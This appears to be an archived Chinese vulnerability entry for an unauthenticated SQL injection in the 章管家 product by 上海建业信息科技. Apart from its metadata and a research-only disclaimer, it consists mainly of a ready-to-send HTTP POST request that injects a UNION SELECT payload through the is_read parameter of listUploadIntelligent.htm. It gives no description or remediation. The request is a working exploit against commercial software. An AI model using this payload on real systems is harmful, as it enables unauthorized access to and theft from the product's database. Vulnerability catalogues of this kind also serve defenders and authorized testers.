---
title: 上海建业信息科技 章管家 listUploadIntelligent 未授权 SQL注入漏洞
cve: ''
severity: 高危
type: ''
vendor: ''
product: 章管家
published: '2024-08-15'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12302
biupoc_url: https://poc.biu.life/ti/srNsIuBkx2nIu-ThKUFmueN91Hv3uAuLd469o4lEKaAs9XWyB-2q3-Eg2sLtQJNqnGrG54OOjHugfI7-6EsKxX0stnfhFnrR-HW4FsbEgCKaG77c3-mw7dUf5HM_Zi4-FC3HSpfUabWWlU4IUQ
references: []
---

# 上海建业信息科技 章管家 listUploadIntelligent 未授权 SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/srNsIuBkx2nIu-ThKUFmueN91Hv3uAuLd469o4lEKaAs9XWyB-2q3-Eg2sLtQJNqnGrG54OOjHugfI7-6EsKxX0stnfhFnrR-HW4FsbEgCKaG77c3-mw7dUf5HM_Zi4-FC3HSpfUabWWlU4IUQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：章管家
- **收录日期**：2024-08-15
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /app/message/listUploadIntelligent.htm?token=dingtalk_token HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

person_id=1&unit_id=1&pageNo=1&is_read=-1 union select md5(1),2,3,4,5,6,7,8,9,10,11,12 --
```

独立文件：[`pocs/2024/2024_上海建业信息科技-章管家-listuploadintelligent-未授权-sql注入漏洞.http`](../../pocs/2024/2024_上海建业信息科技-章管家-listuploadintelligent-未授权-sql注入漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=12302
- 无
